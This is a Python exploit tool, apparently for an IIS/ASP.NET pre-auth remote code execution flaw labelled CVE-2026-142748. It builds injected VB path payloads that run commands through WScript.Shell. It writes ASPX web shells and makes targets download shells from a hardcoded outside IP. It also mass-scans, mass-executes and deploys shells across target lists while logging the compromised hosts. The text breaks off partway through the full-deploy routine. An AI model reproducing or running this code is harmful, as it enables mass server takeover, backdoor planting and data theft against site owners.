# -*- coding: utf-8 -*-
# By:Nxploited ( Khaled Alenazi )
import os
import sys
import re
import uuid
import random
import string
import socket
import ssl
import time
import threading
from urllib.parse import urlsplit
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    print("[!] pip install requests")
    sys.exit(1)

try:
    from rich.console import Console
    from rich.prompt import Prompt, IntPrompt, Confirm
    from rich.table import Table
    from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
    from rich import box
except ImportError:
    print("[!] pip install rich")
    sys.exit(1)

console = Console()
write_lock = threading.Lock()
SIGNATURE = "Nx-zD"
RESULTS_FILE = "Nx_nemesiis.txt"
SHELLS_ASPX = "Nx_shellsaspx.txt"
SHELLS_PHP = "Nx_shellsphp.txt"
RCE_FILE = "Nx_RCE.txt"

CVE = "CVE-2026-142748"
PRODUCT = "NemesIIS"
PLATFORM = "Microsoft IIS / ASP.NET"
FEATURES = "Pre-Auth RCE"
BYLINE = "By: Nxploited ( Khaled Alenazi )"
DEFAULT_SRC = "http://102.220.160.82"

LOGO = (
    "   \u2584\u2588\u2588\u2588\u2588\u2588\u2588\u2588     \u2588\u2588\u2588\u2588\u2588\u2588",
    "   \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588   \u2584\u2588\u2588\u2588\u2588\u2588\u2580",
    "  \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588  \u2588\u2588\u2588\u2588\u2588\u2588  \u2588\u2588\u2588\u2588\u2588\u2588\u2584  \u2584\u2588\u2588\u2588\u2588\u2588\u2588\u2580",
    "  \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2584\u2588\u2588\u2588\u2588\u2588\u2588   \u2588\u2588\u2588\u2588\u2588\u2588\u2584\u2588\u2588\u2588\u2588\u2588\u2580\u2580",
    " \u2584\u2588\u2588\u2588\u2588\u2588\u2588\u2580\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588     \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2580",
    " \u2588\u2588\u2588\u2588\u2588\u2588\u2588  \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588   \u2584\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2584",
    "\u2584\u2588\u2588\u2588\u2588\u2588\u2588\u2580   \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2580 \u2584\u2588\u2588\u2588\u2588\u2588\u2580\u2588\u2588\u2588\u2588\u2588\u2588\u2588",
    "\u2588\u2588\u2588\u2588\u2588\u2588\u2588     \u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2584\u2588\u2588\u2588\u2588\u2588\u2580   \u2580\u2588\u2588\u2588\u2588\u2588\u2588\u2584",
)

LS = "%E2%80%A8"
LQ = "%E2%80%9C"
RQ = "%E2%80%9D"
MARKER_HDR = "X-NxD"

WINSXS_DIRS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
)


def show_banner():
    left_lines = list(LOGO)
    right_lines = [
        "",
        f" {PLATFORM}",
        "",
        f"   [bold red]{PRODUCT}[/bold red]",
        "",
        " " + "\u2500" * 29,
        "",
        f" {FEATURES}",
    ]
    table = Table(show_header=False, box=box.ROUNDED, padding=(0, 1))
    table.add_column(width=45)
    table.add_column(width=31)
    table.add_row(f"[bold red]{chr(10).join(left_lines)}[/bold red]", "\n".join(right_lines))
    table.add_section()
    table.add_row(f"  {BYLINE}", f"[dim]{CVE}[/dim]")
    console.print(table)


def normalize_url(target):
    target = target.strip()
    if not target.startswith("http://") and not target.startswith("https://"):
        target = "https://" + target
    return target.rstrip("/")


def _rand_name(ext):
    s = ''.join(random.choices(string.ascii_lowercase + string.digits, k=2))
    return f"Nx_{s}{ext}"


_URL_SAFE = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~!$&'()*+,;:=@")


def _url_safe(text):
    out = []
    for ch in text:
        if ch in _URL_SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append(f"%{b:02X}")
    return "".join(out)


def _cmd_vb(text):
    out = []
    for ch in text:
        if ch == "/":
            out.append(RQ + "%26Chr(47)%26" + LQ)
        elif ch == "\\":
            out.append(RQ + "%26Chr(92)%26" + LQ)
        elif ch in _URL_SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append(f"%{b:02X}")
    return "".join(out)


def get_session():
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    s.max_redirects = 5
    return s


def detect_aspnet(url, timeout=8):
    for method in ("get", "head"):
        try:
            s = get_session()
            r = getattr(s, method)(url + "/", timeout=timeout, allow_redirects=True)
            server = r.headers.get("Server", "")
            powered = r.headers.get("X-Powered-By", "")
            aspnet = r.headers.get("X-AspNet-Version", "")
            is_target = "iis" in server.lower() or "asp.net" in powered.lower() or aspnet != ""
            iis_ver = ""
            m = re.search(r"IIS/(\d+\.?\d*)", server, re.I)
            if m:
                iis_ver = m.group(1)
            if is_target:
                return True, iis_ver, aspnet
        except Exception:
            continue
    return False, "", ""


def build_vb_detect(nonce):
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20r=HttpContext.Current.Response",
        "r.Write(" + LQ + "Nx-z" + RQ + ")",
        "r.Write(" + LQ + "D:" + RQ + ")",
        "r.Write(System.Environment.MachineName)",
        "r.Headers(" + LQ + MARKER_HDR + RQ + ")=" + LQ + nonce + RQ,
        "r.Flush",
        "r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def build_vb_exec(nonce, cmd):
    cmd_safe = _cmd_vb(cmd)
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20r=HttpContext.Current.Response",
        "r.Write(" + LQ + "Nx-zD:" + RQ + "%26CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + LQ + "cmd%20" + RQ + "%26Chr(47)%26" + LQ + "c%20" + cmd_safe + RQ + ").StdOut.ReadAll):r.Flush:r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def build_vb_shell_write(shell_name):
    name_safe = _url_safe(shell_name)
    shell_expr = (
        LQ + "%3C%25=CreateObject(" + RQ
        + "%26Replace(" + LQ + "~WScript.Shell~).Exec(Request(~c~))" + RQ
        + "," + LQ + "~" + RQ + ",Chr(34))"
        + "%26" + LQ + ".StdOut.ReadAll%25%3E" + RQ
    )
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "System.IO.File.WriteAllText(HttpRuntime.AppDomainAppPath%26" + LQ + name_safe + RQ + "," + shell_expr + ")",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def _vb_url_expr(url_str):
    parts = []
    buf = ""
    for ch in url_str:
        if ch == "/":
            if buf:
                parts.append(LQ + buf + RQ)
                buf = ""
            parts.append("Chr(47)")
        elif ch in _URL_SAFE:
            buf += ch
        else:
            for b in ch.encode("utf-8"):
                buf += f"%{b:02X}"
    if buf:
        parts.append(LQ + buf + RQ)
    return "%26".join(parts)


def build_vb_download(dl_url, target_name):
    name_safe = _url_safe(target_name)
    url_expr = _vb_url_expr(dl_url)
    dl_line = (
        "Dim%20c=New%20System.Net.WebClient:c.DownloadFile("
        + url_expr
        + ",w%20%26" + LQ + name_safe + RQ + ")"
    )
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20w=System.Web.HttpRuntime.AppDomainAppPath",
        dl_line,
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def build_vb_download_v2(dl_url, target_name):
    name_safe = _url_safe(target_name)
    url_expr = _vb_url_expr(dl_url)
    mappath_arg = LQ + "~" + RQ + "%26Chr(47)%26" + LQ + name_safe + RQ
    dl_line = (
        "Dim%20c=New%20Net.WebClient:c.DownloadFile("
        + url_expr
        + ",HttpContext.Current.Server.MapPath(" + mappath_arg + "))"
    )
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        dl_line,
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def build_vb_webroot():
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20r=HttpContext.Current.Response",
        "r.Write(" + LQ + "Nx-zD:" + RQ + "%26System.Web.HttpRuntime.AppDomainAppPath)",
        "r.Flush",
        "r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def build_vb_webroot_alt():
    return (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20r=HttpContext.Current.Response",
        "r.Write(" + LQ + "Nx-zD:" + RQ + "%26HttpContext.Current.Request.PhysicalApplicationPath)",
        "r.Flush",
        "r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )


def discover_webroot(url, wdir=None, timeout=15):
    vb = build_vb_webroot()
    ok, data, found_wdir, st = _fire(url, vb, timeout, wdir=wdir)
    if ok and data:
        return data.strip().rstrip("\\")
    vb2 = build_vb_webroot_alt()
    ok2, data2, found_wdir2, st2 = _fire(url, vb2, timeout, wdir=wdir)
    if ok2 and data2:
        return data2.strip().rstrip("\\")
    return None


def download_shell(url, dl_url, target_name="nx.aspx", wdir=None, timeout=25):
    if not wdir:
        ok, _, wdir = try_detect(url, timeout)
        if not ok or not wdir:
            return None
    for builder in (build_vb_download, build_vb_download_v2):
        vb = builder(dl_url, target_name)
        plen = len(build_exploit_path(wdir, vb))
        if plen > 680:
            continue
        _fire_blind(url, vb, wdir, timeout)
        time.sleep(2)
        result = verify_shell(url, target_name, timeout)
        if result:
            return result
        _fire_blind(url, vb, wdir, timeout)
        time.sleep(3)
        result = verify_shell(url, target_name, timeout)
        if result:
            return result
    return None


def build_exploit_path(winsxs_dir, vb_lines):
    vb_part = "/(X(A))/" + LS.join(vb_lines + ("'",))
    tail = "/Windows/WinSxS/" + winsxs_dir + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    return vb_part + "/..." * 8 + tail


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def send_raw(host, port, path, use_tls, timeout=15):
    raw = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + host + "\r\n"
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if use_tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(raw)
        chunks, total = [], 0
        while True:
            try:
                chunk = sock.recv(65536)
                if not chunk:
                    break
                chunks.append(chunk)
                total += len(chunk)
                if total > 524288:
                    break
            except (socket.timeout, ConnectionError, OSError):
                break
        return b"".join(chunks)
    finally:
        sock.close()


def parse_response(raw):
    if not raw:
        return None, {}, b""
    head, _, body = raw.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    status = None
    if lines:
        parts = lines[0].decode("latin-1", errors="replace").split(" ")
        if len(parts) > 1 and parts[1].isdigit():
            status = int(parts[1])
    headers = {}
    for line in lines[1:]:
        if b":" in line:
            k, _, v = line.partition(b":")
            headers[k.strip().lower().decode("latin-1", errors="replace")] = v.strip().decode("latin-1", errors="replace")
    if headers.get("transfer-encoding", "").lower() == "chunked":
        body = dechunk(body)
    return status, headers, body


def _is_real_output(data):
    if data is None:
        return False
    if data == "":
        return True
    bad = ("CreateObject", "WScript.Shell", "End Sub", "Sub R(", "&amp;", "#ExternalSource", "Shared Sub")
    for b in bad:
        if b in data:
            return False
    return True


def _fire_blind(url, vb_lines, wdir, timeout=15):
    parsed = urlsplit(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_tls = parsed.scheme == "https"
    try:
        path = build_exploit_path(wdir, vb_lines)
        send_raw(host, port, path, use_tls, timeout)
        return True
    except Exception:
        return False


def _fire(url, vb_lines, timeout=15, wdir=None):
    parsed = urlsplit(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_tls = parsed.scheme == "https"
    consecutive_400 = 0

    dirs = ([wdir] + [d for d in WINSXS_DIRS if d != wdir]) if wdir else WINSXS_DIRS
    for winsxs_dir in dirs:
        try:
            path = build_exploit_path(winsxs_dir, vb_lines)
            raw = send_raw(host, port, path, use_tls, timeout)
            status, headers, body = parse_response(raw)
            if status is None:
                consecutive_400 = 0
                continue

            hdr_val = headers.get(MARKER_HDR.lower(), headers.get("x-nxd", ""))
            m = re.search(rb"Nx-zD:([\s\S]*)", body) if body else None

            if status == 200 and (m or hdr_val):
                data = m.group(1).decode("utf-8", errors="replace").rstrip("\r\n\x00") if m else ""
                return True, data, winsxs_dir, status

            if status == 400:
                consecutive_400 += 1
                if consecutive_400 >= 2:
                    return False, "patched", None, 400
            else:
                consecutive_400 = 0
        except Exception:
            consecutive_400 = 0
            continue
    return False, None, None, 0


def try_detect(url, timeout=15):
    nonce = uuid.uuid4().hex[:8]
    vb = build_vb_detect(nonce)
    ok, data, wdir, st = _fire(url, vb, timeout)
    if ok:
        machine = ""
        m2 = re.match(r"([^\s<>&\"']{1,63})", data)
        if m2:
            machine = m2.group(1)
        return True, machine, wdir
    if data == "patched":
        return False, "patched", None
    return False, None, None


def exec_cmd(url, cmd, timeout=20, wdir=None):
    nonce = uuid.uuid4().hex[:8]
    vb = build_vb_exec(nonce, cmd)
    ok, data, found_wdir, st = _fire(url, vb, timeout, wdir=wdir)
    if ok and _is_real_output(data):
        return data
    if data == "patched":
        return "[PATCHED]"
    return None


def upload_shell(url, shell_name="nx.aspx", wdir=None, timeout=25, dl_url=None):
    if not wdir:
        ok, machine, wdir = try_detect(url, timeout)
        if not ok:
            return None
    if dl_url:
        result = download_shell(url, dl_url, shell_name, wdir, timeout)
        if result:
            return result
    vb = build_vb_shell_write(shell_name)
    _fire_blind(url, vb, wdir, timeout)
    time.sleep(1.5)
    result = verify_shell(url, shell_name, timeout)
    if result:
        return result
    _fire_blind(url, vb, wdir, timeout)
    time.sleep(2)
    return verify_shell(url, shell_name, timeout)


def verify_shell(url, shell_name="nx.aspx", timeout=10):
    try:
        s = get_session()
        shell_url = url.rstrip("/") + "/" + shell_name + "?c=hostname"
        r = s.get(shell_url, timeout=timeout)
        txt = r.text.strip()
        if r.status_code != 200 or len(txt) == 0 or len(txt) > 500:
            return None
        tl = txt.lower()
        if "<html" in tl or "<head" in tl or "<!doctype" in tl or "<body" in tl:
            return None
        if "error" in tl[:80] and "<" in tl[:80]:
            return None
        fake = url.rstrip("/") + "/_nxcheck_" + uuid.uuid4().hex[:6] + ".aspx"
        try:
            r2 = s.get(fake, timeout=timeout)
            if r2.status_code == 200 and abs(len(r2.text) - len(r.text)) < 100:
                return None
        except Exception:
            pass
        return txt
    except Exception:
        pass
    return None


def save_result(line, filename=None):
    fn = filename or RESULTS_FILE
    with write_lock:
        with open(fn, "a", encoding="utf-8") as f:
            f.write(line + "\n")


def process_target(target, timeout=10):
    url = normalize_url(target)
    is_target, iis_ver, aspnet_ver = detect_aspnet(url, timeout)
    if not is_target:
        return "not_iis", url, None
    ok, info, wdir = try_detect(url, timeout + 5)
    if ok:
        save_result(f"[{SIGNATURE}] {url} | machine:{info} | IIS:{iis_ver} | ASP.NET:{aspnet_ver}")
        return "vuln", url, {"iis": iis_ver, "aspnet": aspnet_ver, "machine": info}
    if info == "patched":
        return "patched", url, {"iis": iis_ver, "aspnet": aspnet_ver}
    return "not_vuln", url, {"iis": iis_ver, "aspnet": aspnet_ver}


def process_target_exec(target, cmd, timeout=15):
    url = normalize_url(target)
    is_target, iis_ver, aspnet_ver = detect_aspnet(url, timeout)
    if not is_target:
        return "not_iis", url, None
    ok, machine, wdir = try_detect(url, timeout + 5)
    if not ok:
        if machine == "patched":
            return "patched", url, {"iis": iis_ver, "aspnet": aspnet_ver}
        return "not_vuln", url, {"iis": iis_ver, "aspnet": aspnet_ver}
    output = exec_cmd(url, cmd, timeout + 10, wdir=wdir)
    if output and output != "[PATCHED]":
        cmd_out = output.strip().split("\n")[0].strip()[:120]
        save_result(f"\U0001f480 {url} | {cmd}={cmd_out} | machine:{machine} | IIS:{iis_ver}")
        return "rce", url, {"iis": iis_ver, "aspnet": aspnet_ver, "machine": machine, "output": output.strip()}
    save_result(f"[{SIGNATURE}] {url} | machine:{machine} | IIS:{iis_ver} | exec_failed")
    return "vuln_no_exec", url, {"iis": iis_ver, "aspnet": aspnet_ver, "machine": machine}


def process_target_shell(target, shell_name, timeout=15, dl_url=None):
    url = normalize_url(target)
    is_target, iis_ver, aspnet_ver = detect_aspnet(url, timeout)
    if not is_target:
        return "not_iis", url, None
    ok, machine, wdir = try_detect(url, timeout + 5)
    if not ok:
        if machine == "patched":
            return "patched", url, None
        return "not_vuln", url, None

    verify = upload_shell(url, shell_name, wdir=wdir, timeout=timeout + 10, dl_url=dl_url)
    shell_url = url.rstrip("/") + "/" + shell_name
    if verify:
        sf = SHELLS_PHP if shell_name.endswith(".php") else SHELLS_ASPX
        save_result(f"{shell_url}?c=whoami", sf)
        return "shell_ok", url, {"machine": machine, "iis": iis_ver, "shell_url": shell_url, "verify": verify}

    return "write_fail", url, {"machine": machine, "iis": iis_ver}


def mode_scan(target_file, threads):
    if not os.path.isfile(target_file):
        console.print(f"[red]File not found: {target_file}[/red]")
        sys.exit(1)
    with open(target_file, "r", encoding="utf-8", errors="ignore") as f:
        targets = [line.strip() for line in f if line.strip() and not line.startswith("#")]
    console.print(f"[green]Loaded {len(targets)} targets[/green]")
    console.print(f"[dim]Threads: {threads}  |  Output: {RESULTS_FILE}[/dim]\n")

    stats = {"total": len(targets), "not_iis": 0, "patched": 0, "not_vuln": 0, "vuln": 0, "error": 0}

    with Progress(
        SpinnerColumn(), TextColumn("[progress.description]{task.description}"),
        BarColumn(), TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
        TextColumn("{task.completed}/{task.total}"), TimeElapsedColumn(), console=console,
    ) as progress:
        task = progress.add_task("[cyan]Scanning...", total=len(targets))
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {executor.submit(process_target, t, 10): t for t in targets}
            for future in as_completed(futures):
                try:
                    status, url, info = future.result()
                    stats[status] = stats.get(status, 0) + 1
                    if status == "vuln":
                        console.print(f"\n[bold red]\U0001f480 RCE[/bold red] {url} | [green]{info['machine']}[/green] | IIS/{info['iis']} ASP.NET:{info['aspnet']}")
                except Exception:
                    stats["error"] += 1
                finally:
                    progress.advance(task)

    console.print()
    t = Table(title=f"[bold red]Scan Results \u2014 {SIGNATURE}[/bold red]", box=box.ROUNDED)
    t.add_column("Status", style="bold")
    t.add_column("Count", justify="right")
    t.add_row("Total Targets", str(stats["total"]))
    t.add_row("Not IIS/ASP.NET", str(stats["not_iis"]), style="dim")
    t.add_row("Patched", str(stats["patched"]), style="green")
    t.add_row("IIS (not confirmed)", str(stats["not_vuln"]), style="yellow")
    t.add_row("[bold red]VULNERABLE (RCE)[/bold red]", f"[bold red]{stats['vuln']}[/bold red]")
    t.add_row("Errors", str(stats["error"]), style="dim")
    console.print(t)
    if stats["vuln"] > 0:
        console.print(f"\n[bold green]Results saved to: {RESULTS_FILE}[/bold green]")


def mode_mass_exec(target_file, cmd, threads):
    if not os.path.isfile(target_file):
        console.print(f"[red]File not found: {target_file}[/red]")
        sys.exit(1)
    with open(target_file, "r", encoding="utf-8", errors="ignore") as f:
        targets = [line.strip() for line in f if line.strip() and not line.startswith("#")]
    console.print(f"[green]Loaded {len(targets)} targets[/green]")
    console.print(f"[bold yellow]Command:[/bold yellow] {cmd}")
    console.print(f"[dim]Threads: {threads}  |  Output: {RESULTS_FILE}[/dim]\n")

    stats = {"total": len(targets), "not_iis": 0, "patched": 0, "not_vuln": 0, "rce": 0, "vuln_no_exec": 0, "error": 0}

    with Progress(
        SpinnerColumn(), TextColumn("[progress.description]{task.description}"),
        BarColumn(), TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
        TextColumn("{task.completed}/{task.total}"), TimeElapsedColumn(), console=console,
    ) as progress:
        task = progress.add_task("[cyan]Scanning + Executing...", total=len(targets))
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {executor.submit(process_target_exec, t, cmd, 15): t for t in targets}
            for future in as_completed(futures):
                try:
                    status, url, info = future.result()
                    stats[status] = stats.get(status, 0) + 1
                    if status == "rce":
                        first_line = info["output"].split("\n")[0].strip()[:80]
                        console.print(f"\n[bold red]\U0001f480 RCE[/bold red] {url} | [green]{info['machine']}[/green] | {cmd}=[cyan]{first_line}[/cyan]")
                    elif status == "vuln_no_exec":
                        console.print(f"\n[bold yellow]\u26a0 VULN[/bold yellow] {url} | [green]{info['machine']}[/green] | exec failed")
                except Exception:
                    stats["error"] += 1
                finally:
                    progress.advance(task)

    console.print()
    t = Table(title=f"[bold red]Mass Exec Results \u2014 {SIGNATURE}[/bold red]", box=box.ROUNDED)
    t.add_column("Status", style="bold")
    t.add_column("Count", justify="right")
    t.add_row("Total Targets", str(stats["total"]))
    t.add_row("Not IIS/ASP.NET", str(stats["not_iis"]), style="dim")
    t.add_row("Patched", str(stats["patched"]), style="green")
    t.add_row("IIS (not confirmed)", str(stats["not_vuln"]), style="yellow")
    t.add_row("Vuln (exec failed)", str(stats["vuln_no_exec"]), style="yellow")
    t.add_row("[bold red]RCE CONFIRMED[/bold red]", f"[bold red]{stats['rce']}[/bold red]")
    t.add_row("Errors", str(stats["error"]), style="dim")
    console.print(t)
    if stats["rce"] > 0 or stats["vuln_no_exec"] > 0:
        console.print(f"\n[bold green]Results saved to: {RESULTS_FILE}[/bold green]")


def mode_mass_shell(target_file, shell_name, threads, dl_url=None):
    if not os.path.isfile(target_file):
        console.print(f"[red]File not found: {target_file}[/red]")
        sys.exit(1)
    with open(target_file, "r", encoding="utf-8", errors="ignore") as f:
        targets = [line.strip() for line in f if line.strip() and not line.startswith("#")]
    console.print(f"[green]Loaded {len(targets)} targets[/green]")
    console.print(f"[bold yellow]Shell:[/bold yellow] {shell_name}")
    if dl_url:
        console.print(f"[bold yellow]Download:[/bold yellow] {dl_url}")
    console.print(f"[dim]Threads: {threads}  |  Output: {SHELLS_ASPX} / {SHELLS_PHP}[/dim]\n")

    stats = {"total": len(targets), "not_iis": 0, "patched": 0, "not_vuln": 0, "shell_ok": 0, "shell_unverified": 0, "write_fail": 0, "error": 0}

    with Progress(
        SpinnerColumn(), TextColumn("[progress.description]{task.description}"),
        BarColumn(), TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
        TextColumn("{task.completed}/{task.total}"), TimeElapsedColumn(), console=console,
    ) as progress:
        task = progress.add_task("[cyan]Shell Upload...", total=len(targets))
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {executor.submit(process_target_shell, t, shell_name, 20, dl_url): t for t in targets}
            for future in as_completed(futures):
                try:
                    status, url, info = future.result()
                    stats[status] = stats.get(status, 0) + 1
                    if status == "shell_ok":
                        console.print(f"\n[bold red]\U0001f480 SHELL[/bold red] {info['shell_url']}?c=whoami | [green]{info['machine']}[/green] | verify=[cyan]{info['verify'][:40]}[/cyan]")
                    elif status == "shell_unverified":
                        console.print(f"\n[bold yellow]\u26a0 WRITTEN[/bold yellow] {info['shell_url']} | [green]{info['machine']}[/green] | not verified")
                    elif status == "write_fail":
                        console.print(f"\n[dim]\u2717 WRITE FAIL[/dim] {url} | {info['machine']}")
                except Exception:
                    stats["error"] += 1
                finally:
                    progress.advance(task)

    console.print()
    t = Table(title=f"[bold red]Shell Upload Results \u2014 {SIGNATURE}[/bold red]", box=box.ROUNDED)
    t.add_column("Status", style="bold")
    t.add_column("Count", justify="right")
    t.add_row("Total Targets", str(stats["total"]))
    t.add_row("Not IIS/ASP.NET", str(stats["not_iis"]), style="dim")
    t.add_row("Patched", str(stats["patched"]), style="green")
    t.add_row("IIS (not confirmed)", str(stats["not_vuln"]), style="yellow")
    t.add_row("Write failed", str(stats["write_fail"]), style="yellow")
    t.add_row("Written (not verified)", str(stats["shell_unverified"]), style="yellow")
    t.add_row("[bold red]SHELL VERIFIED[/bold red]", f"[bold red]{stats['shell_ok']}[/bold red]")
    t.add_row("Errors", str(stats["error"]), style="dim")
    console.print(t)
    if stats["shell_ok"] > 0 or stats["shell_unverified"] > 0:
        console.print(f"\n[bold green]Results saved to: {SHELLS_ASPX} / {SHELLS_PHP}[/bold green]")


def mode_full_deploy(target_file, aspx_url, php_url, threads=50):
    if not os.path.isfile(target_file):
        console.print(f"[red]File not found: {target_file}[/red]")
        sys.exit(1)
    with open(target_file, "r", encoding="utf-8", errors="ignore") as f:
        targets = [line.strip() for line in f if line.strip() and not line.startswith("#")]

    total = len(targets)
    console.print(f"  [green]Targets :[/green] {total}")
    console.print(f"  [green]ASPX    :[/green] {aspx_url} \u2192 Nx_??.aspx [dim](random per target)[/dim]")
    console.print(f"  [green]PHP     :[/green] {php_url} \u2192 Nx_??.php [dim](random per target)[/dim]")
    console.print(f"  [dim]Threads: {threads}  |  Output: {SHELLS_ASPX} / {SHELLS_PHP}[/dim]\n")

    shells = []
    rce_n = 0
    vuln_n = 0
    patched_n = 0
    skip_n = 0
    counter_lock = threading.Lock()

    def _scan_and_deploy(raw):
        nonlocal vuln_n, patched_n, skip_n, rce_n
        url = normalize_url(raw)
        r = {"url": url, "status": "skip", "machine": None, "iis": None, "aspx": None, "php": None, "whoami": None}
        try:
            is_iis, iis_ver, _ = detect_aspnet(url, 8)
            if not is_iis:
                with counter_lock:
                    skip_n += 1
                return r
            ok, machine, wdir = try_detect(url, 15)
            if not ok:
                if machine == "patched":
                    r["status"] = "patched"
                    with counter_lock:
                        patched_n += 1
                else:
                    with counter_lock:
                        skip_n += 1
                return r
            r["status"] = "vuln"
            r["machine"] = machine
            r["iis"] = iis_ver
            with counter_lock:
                vuln_n += 1
            save_result(f"[{SIGNATURE}] {url} | machine:{machine} | IIS:{iis_ver}")
            w = exec_cmd(url, "whoami", 25, wdir=wdir)
            if w and w != "[PATCHED]":
                r["whoami"] = w.strip().split("\n")[0].strip()[:80]
                save_result(f"{url} | {r['whoami']}", RCE_FILE)
                with counter_lock:
                    rce_n += 1
